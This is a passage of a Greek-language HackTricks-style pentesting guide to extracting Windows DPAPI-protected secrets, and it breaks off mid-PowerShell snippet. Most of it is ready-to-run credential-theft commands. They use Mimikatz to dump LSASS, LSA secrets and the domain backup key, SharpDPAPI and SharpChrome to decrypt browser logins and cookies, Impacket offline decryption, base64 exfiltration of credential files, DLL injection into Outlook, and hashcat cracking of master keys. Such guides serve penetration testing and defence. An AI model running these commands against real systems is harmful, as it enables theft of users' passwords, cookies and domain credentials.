# <span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - Εξαγωγή κωδικών πρόσβασης

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>Τι είναι το DPAPI

Το Data Protection API (DPAPI) χρησιμοποιείται κυρίως στο λειτουργικό σύστημα Windows για την **συμμετρική κρυπτογράφηση ασύμμετρων ιδιωτικών κλειδιών**, αξιοποιώντας μυστικά χρήστη ή συστήματος ως σημαντική πηγή εντροπίας. Αυτή η προσέγγιση απλοποιεί την κρυπτογράφηση για τους προγραμματιστές, καθώς τους επιτρέπει να κρυπτογραφούν δεδομένα με ένα κλειδί που προκύπτει από τα μυστικά σύνδεσης του χρήστη ή, στην περίπτωση κρυπτογράφησης συστήματος, από τα μυστικά ελέγχου ταυτότητας τομέα του συστήματος, καταργώντας έτσι την ανάγκη οι προγραμματιστές να διαχειρίζονται οι ίδιοι την προστασία του κλειδιού κρυπτογράφησης.

Ο συνηθέστερος τρόπος χρήσης του DPAPI είναι μέσω των συναρτήσεων **`CryptProtectData` και `CryptUnprotectData`** , οι οποίες επιτρέπουν στις εφαρμογές να κρυπτογραφούν και να αποκρυπτογραφούν δεδομένα χρησιμοποιώντας το πλαίσιο ασφαλείας της τρέχουσας συνδεδεμένης διεργασίας. Από προεπιλογή, τα δεδομένα μπορούν να αποκρυπτογραφηθούν μόνο από το ίδιο πλαίσιο χρήστη ή συστήματος που τα κρυπτογράφησε.<sup>[[2]](#references)[[3]](#references)</sup>

Αυτές οι συναρτήσεις δέχονται επίσης μια προαιρετική **παράμετρο εντροπίας** που χρησιμοποιείται κατά την κρυπτογράφηση και την αποκρυπτογράφηση. Τα δεδομένα που προστατεύονται με προαιρετική εντροπία απαιτούν την ίδια τιμή εντροπίας για την αποκρυπτογράφηση.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="users-key-generation"></span>Δημιουργία κλειδιού χρήστη

Το DPAPI παράγει μια τιμή ειδική για τον χρήστη (συχνά αποκαλούμενη **προκλειδί**) από τα διαπιστευτήρια του χρήστη. Η ακριβής διαδικασία παραγωγής εξαρτάται από τον λογαριασμό και την έκδοση του λειτουργικού συστήματος. Για παράδειγμα, το Impacket δοκιμάζει μια διαδρομή HMAC-SHA1 που βασίζεται στην τιμή κατακερματισμού SHA-1 του κωδικού πρόσβασης σε UTF-16LE, μια άλλη που βασίζεται στην τιμή κατακερματισμού MD4/NT του κωδικού πρόσβασης και μια διαδρομή που προκύπτει από PBKDF2-SHA256 για χρήστες με προστασία. Γι' αυτό τα εργαλεία εκτός σύνδεσης μπορούν συχνά να παράγουν τα απαιτούμενα δεδομένα είτε από τον κωδικό πρόσβασης σε μορφή απλού κειμένου είτε από μια διαθέσιμη τιμή κατακερματισμού NT.<sup>[[2]](#references)[[10]](#references)</sup>

Αυτό είναι ιδιαίτερα ενδιαφέρον, επειδή αν ένας εισβολέας αποκτήσει την τιμή κατακερματισμού του κωδικού πρόσβασης του χρήστη, μπορεί να:

- **Αποκρυπτογραφήσει οποιαδήποτε δεδομένα έχουν κρυπτογραφηθεί με DPAPI** χρησιμοποιώντας το κλειδί αυτού του χρήστη, χωρίς να χρειάζεται να επικοινωνήσει με κάποιο API
- Προσπαθήσει να **σπάσει τον κωδικό πρόσβασης** εκτός σύνδεσης, δοκιμάζοντας να δημιουργήσει το έγκυρο κλειδί DPAPI

Το DPAPI διατηρεί ένα ή περισσότερα **κύρια κλειδιά** για κάθε χρήστη, αντί να δημιουργεί νέο κύριο κλειδί για κάθε προστατευμένο blob. Κάθε κύριο κλειδί έχει ένα **GUID** (Καθολικά Μοναδικό Αναγνωριστικό) και ένα κρυπτογραφημένο blob καταγράφει ποιο κύριο κλειδί το προστατεύει.<sup>[[2]](#references)</sup>

Τα κύρια κλειδιά αποθηκεύονται στον κατάλογο **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** , όπου το `{SID}` είναι το Αναγνωριστικό Ασφαλείας του χρήστη. Το αρχείο του κύριου κλειδιού περιέχει δεδομένα προστατευμένα από το **προκλειδί** του χρήστη και, για χρήστες τομέα, δεδομένα ανάκτησης προστατευμένα από ένα **εφεδρικό κλειδί τομέα**.<sup>[[2]](#references)</sup>

Σημειώστε ότι το **κλειδί τομέα που χρησιμοποιείται για την κρυπτογράφηση του κύριου κλειδιού βρίσκεται στους ελεγκτές τομέα και δεν αλλάζει ποτέ**, οπότε αν ένας εισβολέας αποκτήσει πρόσβαση στον ελεγκτή τομέα, μπορεί να ανακτήσει το εφεδρικό κλειδί τομέα και να αποκρυπτογραφήσει τα κύρια κλειδιά όλων των χρηστών του τομέα.<sup>[[2]](#references)</sup>

Οι κρυπτογραφημένες δομές blob περιέχουν στις κεφαλίδες τους το **GUID του κύριου κλειδιού** που χρησιμοποιήθηκε για την κρυπτογράφηση των δεδομένων.

> [!TIP]
> Τα κρυπτογραφημένα blob του DPAPI ξεκινούν με **`01 00 00 00`**

Εντοπισμός κύριων κλειδιών:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Έτσι θα φαίνεται ένα σύνολο κύριων κλειδιών ενός χρήστη:

![Τι είναι το DPAPI – Δημιουργία κλειδιών χρηστών: Έτσι μοιάζουν τα κύρια κλειδιά ενός χρήστη](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Δημιουργία κλειδιού υπολογιστή/συστήματος

Αυτό είναι το κλειδί που χρησιμοποιεί ο υπολογιστής για την κρυπτογράφηση δεδομένων. Βασίζεται στο **μυστικό LSA DPAPI_SYSTEM**, ένα ειδικό κλειδί στο οποίο έχει πρόσβαση μόνο ο χρήστης SYSTEM. Αυτό το κλειδί χρησιμοποιείται για την κρυπτογράφηση δεδομένων στα οποία πρέπει να έχει πρόσβαση το ίδιο το σύστημα, όπως διαπιστευτήρια σε επίπεδο υπολογιστή ή μυστικά σε όλο το σύστημα.<sup>[[2]](#references)</sup>

Σημειώστε ότι αυτά τα κλειδιά **δεν διαθέτουν αντίγραφο ασφαλείας τομέα** , επομένως είναι προσβάσιμα μόνο τοπικά:

- Το **Mimikatz** μπορεί να αποκτήσει πρόσβαση σε αυτά απορρίπτοντας τα μυστικά LSA με την εντολή: `mimikatz lsadump::secrets`
- Το μυστικό αποθηκεύεται στο μητρώο, επομένως ένας διαχειριστής θα μπορούσε να **τροποποιήσει τα δικαιώματα DACL για να αποκτήσει πρόσβαση σε αυτό**. Η διαδρομή στο μητρώο είναι: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Είναι επίσης δυνατή η εξαγωγή εκτός σύνδεσης από τις κυψέλες του μητρώου. Για παράδειγμα, ως διαχειριστής στον υπολογιστή-στόχο, αποθηκεύστε τις κυψέλες και εξαγάγετέ τις:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Στη συνέχεια, στον υπολογιστή ανάλυσης, ανακτήστε το μυστικό LSA DPAPI_SYSTEM από τις κυψέλες και χρησιμοποιήστε το για να αποκρυπτογραφήσετε αντικείμενα DPAPI εμβέλειας υπολογιστή (για παράδειγμα, διαπιστευτήρια εφαρμογών ή προφίλ Wi-Fi που προστατεύονται από τον υπολογιστή):

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Παράδειγμα DPAPI ειδικά για το Veeam:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>Δεδομένα που προστατεύονται από το DPAPI

Στα προσωπικά δεδομένα που προστατεύονται από το DPAPI περιλαμβάνονται:

- Διαπιστευτήρια των Windows
- Κωδικοί πρόσβασης και δεδομένα αυτόματης συμπλήρωσης του Internet Explorer και του Google Chrome
- Κωδικοί πρόσβασης ηλεκτρονικού ταχυδρομείου και εσωτερικών λογαριασμών FTP για εφαρμογές όπως το Outlook και το Windows Mail
- Κωδικοί πρόσβασης για κοινόχρηστους φακέλους, πόρους, ασύρματα δίκτυα και το Windows Vault, συμπεριλαμβανομένων κλειδιών κρυπτογράφησης
- Κωδικοί πρόσβασης για συνδέσεις απομακρυσμένης επιφάνειας εργασίας, .NET Passport και ιδιωτικά κλειδιά για διάφορες χρήσεις κρυπτογράφησης και ελέγχου ταυτότητας
- Κωδικοί πρόσβασης δικτύου που διαχειρίζεται η Διαχείριση διαπιστευτηρίων και προσωπικά δεδομένα σε εφαρμογές που χρησιμοποιούν το CryptProtectData, όπως το Skype, το MSN Messenger και άλλες
- Κρυπτογραφημένα αντικείμενα μέσα στο μητρώο
- ...

Τα δεδομένα που προστατεύονται από το σύστημα περιλαμβάνουν:
- Κωδικούς πρόσβασης Wi-Fi
- ...

Οι κωδικοί πρόσβασης προγραμματισμένων εργασιών αποτελούν ξεχωριστό ζήτημα μυστικών LSA. Μια εργασία που έχει καταχωριστεί με [τύπο σύνδεσης με κωδικό πρόσβασης](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) μπορεί να αποθηκεύσει έναν κωδικό πρόσβασης για ανάκτηση τοπικού διαχειριστή/SYSTEM· μια εργασία S4U ή με διαδραστικό διακριτικό δεν αποδεικνύει ότι αποθηκεύτηκε κωδικός πρόσβασης. Ο κύριος και ο τύπος σύνδεσης μιας εργασίας αποτελούν ισχυρότερες ενδείξεις από το όνομα του λογαριασμού εκτέλεσης από μόνο του.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Επιλογές εξαγωγής κύριου κλειδιού

- Αν ο χρήστης έχει δικαιώματα διαχειριστή τομέα, μπορεί να αποκτήσει πρόσβαση στο **εφεδρικό κλειδί τομέα** για να αποκρυπτογραφήσει όλα τα κύρια κλειδιά χρηστών στον τομέα:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Με δικαιώματα τοπικού διαχειριστή, είναι δυνατή η **πρόσβαση στη μνήμη LSASS** για την εξαγωγή των κύριων κλειδιών DPAPI όλων των συνδεδεμένων χρηστών και του κλειδιού SYSTEM.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Αν ο χρήστης έχει δικαιώματα τοπικού διαχειριστή, μπορεί να αποκτήσει πρόσβαση στο **μυστικό LSA DPAPI_SYSTEM** για να αποκρυπτογραφήσει τα κύρια κλειδιά του υπολογιστή:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Αν είναι γνωστός ο κωδικός πρόσβασης ή το κατακερματισμένο NTLM του χρήστη, μπορείτε να **αποκρυπτογραφήσετε απευθείας τα κύρια κλειδιά του χρήστη**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Αν βρίσκεστε σε συνεδρία ως ο χρήστης, μπορείτε να ζητήσετε από τον DC το **εφεδρικό κλειδί για την αποκρυπτογράφηση των κύριων κλειδιών μέσω RPC**. Αν είστε τοπικός διαχειριστής και ο χρήστης έχει συνδεθεί, μπορείτε να **υποκλέψετε το διακριτικό συνεδρίας του** για αυτό:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="list-vault"></span>Λίστα Vault

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>Πρόσβαση σε κρυπτογραφημένα δεδομένα DPAPI

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>Εύρεση κρυπτογραφημένων δεδομένων DPAPI

Τα **προστατευμένα αρχεία** των κοινών χρηστών βρίσκονται στα εξής σημεία:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Ελέγξτε επίσης τις διαδρομές παραπάνω, αντικαθιστώντας το `\Roaming\` με `\Local\`.

Παραδείγματα απαρίθμησης:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

Το [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI) μπορεί να εντοπίσει κρυπτογραφημένα blob DPAPI στο σύστημα αρχείων, στο μητρώο και σε blob B64:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

Σημειώστε ότι το [**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (από το ίδιο αποθετήριο) μπορεί να χρησιμοποιηθεί για την αποκρυπτογράφηση ευαίσθητων δεδομένων που προστατεύονται με DPAPI, όπως τα cookies.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Σύντομες οδηγίες για Chromium/Edge/Electron (SharpChrome)

- Τρέχων χρήστης, διαδραστική αποκρυπτογράφηση αποθηκευμένων συνδέσεων/cookies (λειτουργεί ακόμη και με cookies δεσμευμένα στην εφαρμογή στο Chrome 127+, καθώς το πρόσθετο κλειδί ανακτάται από τη Διαχείριση διαπιστευτηρίων του χρήστη κατά την εκτέλεση στο πλαίσιο του χρήστη):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Ανάλυση εκτός σύνδεσης όταν διαθέτετε μόνο αρχεία. Αρχικά εξαγάγετε το κλειδί κατάστασης AES από το «Local State» του προφίλ και, στη συνέχεια, χρησιμοποιήστε το για να αποκρυπτογραφήσετε τη βάση δεδομένων cookies:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- Διαλογή σε επίπεδο τομέα/απομακρυσμένη διαλογή όταν έχετε το εφεδρικό κλειδί τομέα DPAPI (PVK) και δικαιώματα διαχειριστή στον υπολογιστή-στόχο:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Αν έχετε το προκλειδί/κλειδί διαπιστευτηρίων DPAPI ενός χρήστη (από το LSASS), μπορείτε να παραλείψετε την παραβίαση του κωδικού πρόσβασης και να αποκρυπτογραφήσετε απευθείας τα δεδομένα του προφίλ:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Σημειώσεις
- Οι νεότερες εκδόσεις Chrome/Edge ενδέχεται να αποθηκεύουν ορισμένα cookies χρησιμοποιώντας κρυπτογράφηση «App-Bound». Δεν είναι δυνατή η αποκρυπτογράφηση αυτών των συγκεκριμένων cookies εκτός σύνδεσης χωρίς το πρόσθετο κλειδί App-Bound· εκτελέστε το SharpChrome στο πλαίσιο του χρήστη-στόχου για να το ανακτήσει αυτόματα. Δείτε την ανάρτηση ιστολογίου ασφαλείας του Chrome που αναφέρεται παρακάτω.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Πρόσβαση σε κλειδιά και δεδομένα

- **Χρησιμοποιήστε το SharpDPAPI** για να ανακτήσετε διαπιστευτήρια από αρχεία κρυπτογραφημένα με DPAPI στην τρέχουσα συνεδρία:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Λάβετε πληροφορίες για τα διαπιστευτήρια** , όπως τα κρυπτογραφημένα δεδομένα και το guidMasterKey.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Πρόσβαση στα κύρια κλειδιά**:

Αποκρυπτογραφήστε ένα κύριο κλειδί χρήστη ζητώντας το **εφεδρικό κλειδί τομέα** μέσω RPC:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

Το εργαλείο **SharpDPAPI** υποστηρίζει επίσης τα ακόλουθα ορίσματα για την αποκρυπτογράφηση κύριων κλειδιών (σημειώστε ότι μπορείτε να χρησιμοποιήσετε το `/rpc` για να λάβετε το εφεδρικό κλειδί του τομέα, το `/password` για να χρησιμοποιήσετε έναν κωδικό πρόσβασης σε μορφή απλού κειμένου ή το `/pvk` για να καθορίσετε ένα αρχείο ιδιωτικού κλειδιού τομέα DPAPI...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Αποκρυπτογραφήστε δεδομένα χρησιμοποιώντας ένα κύριο κλειδί**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

Το εργαλείο **SharpDPAPI** υποστηρίζει επίσης τα ακόλουθα ορίσματα για την αποκρυπτογράφηση `credentials|vaults|rdg|keepass|triage|blob|ps` (σημειώστε ότι μπορείτε να χρησιμοποιήσετε το `/rpc` για να λάβετε το εφεδρικό κλειδί του τομέα, το `/password` για να χρησιμοποιήσετε έναν κωδικό πρόσβασης σε μορφή απλού κειμένου, το `/pvk` για να καθορίσετε ένα αρχείο ιδιωτικού κλειδιού τομέα DPAPI και το `/unprotect` για να χρησιμοποιήσετε την τρέχουσα συνεδρία του χρήστη...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- Απευθείας χρήση προκλειδιού/κλειδιού διαπιστευτηρίων DPAPI (δεν απαιτείται κωδικός πρόσβασης)

Αν μπορείτε να κάνετε αποτύπωση του LSASS, το Mimikatz συχνά αποκαλύπτει ένα κλειδί DPAPI ανά σύνδεση, το οποίο μπορεί να χρησιμοποιηθεί για την αποκρυπτογράφηση των κύριων κλειδιών του χρήστη χωρίς να γνωρίζετε τον κωδικό πρόσβασης σε μορφή απλού κειμένου. Περάστε απευθείας αυτήν την τιμή στο εργαλείο:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- Αποκρυπτογραφήστε δεδομένα χρησιμοποιώντας την **τρέχουσα συνεδρία χρήστη**:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Αποκρυπτογράφηση εκτός σύνδεσης με το Impacket dpapi.py

Αν έχετε το SID και τον κωδικό πρόσβασης (ή το NT hash) του χρήστη-θύματος, μπορείτε να αποκρυπτογραφήσετε κύρια κλειδιά DPAPI και αντικείμενα blob του Credential Manager εξ ολοκλήρου εκτός σύνδεσης χρησιμοποιώντας το dpapi.py του Impacket.<sup>[[10]](#references)[[11]](#references)</sup>

- Εντοπίστε τα σχετικά τεχνουργήματα στον δίσκο:
  - Blob του Credential Manager: %APPDATA%\Microsoft\Credentials\<hex>
  - Αντίστοιχο κύριο κλειδί: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Αν τα εργαλεία μεταφοράς αρχείων δεν λειτουργούν αξιόπιστα, κωδικοποιήστε τα αρχεία σε base64 στο σύστημα-στόχο και αντιγράψτε την έξοδο:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Αποκρυπτογραφήστε το κύριο κλειδί με το SID και τον κωδικό πρόσβασης/hash του χρήστη:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Χρησιμοποιήστε το αποκρυπτογραφημένο κύριο κλειδί για να αποκρυπτογραφήσετε το blob διαπιστευτηρίων:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Αυτή η διαδικασία συχνά ανακτά διαπιστευτήρια τομέα που έχουν αποθηκευτεί από εφαρμογές μέσω του Windows Credential Manager, συμπεριλαμβανομένων λογαριασμών διαχειριστή (π.χ. `*_adm`).

---

### <span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>Χειρισμός προαιρετικής εντροπίας («εντροπία τρίτου μέρους»)

Ορισμένες εφαρμογές περνούν μια πρόσθετη τιμή **εντροπίας** στη `CryptProtectData`. Χωρίς αυτήν την τιμή, το blob δεν μπορεί να αποκρυπτογραφηθεί, ακόμη κι αν είναι γνωστό το σωστό κύριο κλειδί. Επομένως, η απόκτηση της εντροπίας είναι απαραίτητη όταν στοχεύετε διαπιστευτήρια που προστατεύονται με αυτόν τον τρόπο (π.χ. Microsoft Outlook, ορισμένα προγράμματα-πελάτες VPN).

Το [**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022) είναι μια βιβλιοθήκη DLL σε λειτουργία χρήστη, η οποία παρεμβάλλεται στις συναρτήσεις DPAPI εντός της διεργασίας-στόχου και καταγράφει με διαφάνεια κάθε προαιρετική εντροπία που παρέχεται. Η εκτέλεση του EntropyCapture σε λειτουργία **εισαγωγής DLL** σε διεργασίες όπως οι `outlook.exe` ή `vpnclient.exe` δημιουργεί ένα αρχείο που αντιστοιχίζει κάθε buffer εντροπίας στη διεργασία κλήσης και στο blob. Η καταγεγραμμένη εντροπία μπορεί αργότερα να δοθεί στο **SharpDPAPI** (`/entropy:`) ή στο **Mimikatz** (`/entropy:<file>`) για την αποκρυπτογράφηση των δεδομένων.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Παραβίαση masterkeys εκτός σύνδεσης (Hashcat & DPAPISnoop)

Η Microsoft εισήγαγε τη μορφή masterkey **context 3** ξεκινώντας από τα Windows 10 v1607 (2016). Το `hashcat` v6.2.6 (Δεκέμβριος 2023) πρόσθεσε τις λειτουργίες κατακερματισμού **22100** (DPAPI masterkey v1 context ), **22101** (context 1) και **22102** (context 3), επιτρέποντας την παραβίαση κωδικών πρόσβασης χρηστών με επιτάχυνση GPU απευθείας από το αρχείο masterkey. Έτσι, οι επιτιθέμενοι μπορούν να πραγματοποιούν επιθέσεις με λίστες λέξεων ή brute-force χωρίς να αλληλεπιδρούν με το σύστημα-στόχο.<sup>[[7]](#references)</sup>

Το `DPAPISnoop` (2024) αυτοματοποιεί τη διαδικασία:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Το εργαλείο μπορεί επίσης να αναλύει αντικείμενα Credential και Vault, να τα αποκρυπτογραφεί με κλειδιά που έχουν παραβιαστεί και να εξάγει κωδικούς πρόσβασης σε μορφή απλού κειμένου.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="access-other-machine-data"></span>Πρόσβαση σε δεδομένα άλλων μηχανημάτων

Στα **SharpDPAPI και SharpChrome** μπορείτε να καθορίσετε την επιλογή **`/server:HOST`** για να αποκτήσετε πρόσβαση σε δεδομένα απομακρυσμένου μηχανήματος. Φυσικά, πρέπει να μπορείτε να αποκτήσετε πρόσβαση σε αυτό το μηχάνημα· στο ακόλουθο παράδειγμα θεωρείται ότι είναι γνωστό το **εφεδρικό κλειδί κρυπτογράφησης του τομέα**:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>Σύνδεση βάσης δεδομένων διακομιστή αναφορών SSRS

Σε έναν κεντρικό υπολογιστή SQL Server Reporting Services (SSRS), το `RSReportServer.config` μπορεί να περιέχει ένα κρυπτογραφημένο `<Dsn>` για τη βάση δεδομένων του διακομιστή αναφορών.<sup>[[15]](#references)</sup> Το SSRS προστατεύει αυτές τις ρυθμίσεις σύνδεσης με ένα **κλειδί σε επίπεδο τοπικού μηχανήματος**; τα διαπιστευτήρια για εξωτερικές πηγές δεδομένων αναφορών κρυπτογραφούνται αντίθετα στη βάση δεδομένων του διακομιστή αναφορών με το συμμετρικό κλειδί της.<sup>[[14]](#references)</sup>

Στην αναφερόμενη περίπτωση, ο επιτιθέμενος εξήγαγε το `Dsn` και επιχείρησε να αποκρυπτογραφήσει τα αποκωδικοποιημένα από Base64 byte του με τα `ProtectedData.Unprotect` και το πεδίο εφαρμογής `LocalMachine`.<sup>[[13]](#references)</sup>

Με δικαίωμα ανάγνωσης στο αρχείο ρυθμίσεων SSRS του μηχανήματος που το προστάτευσε, εντοπίστε την πραγματική διαδρομή της εγκατάστασης και εξετάστε την τιμή. Η διαδρομή του παραδείγματος αφορά το SSRS 2017 και νεότερες εκδόσεις· η προστασία σε επίπεδο μηχανήματος δεν απαιτεί το πλαίσιο λογαριασμού υπηρεσίας SSRS.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
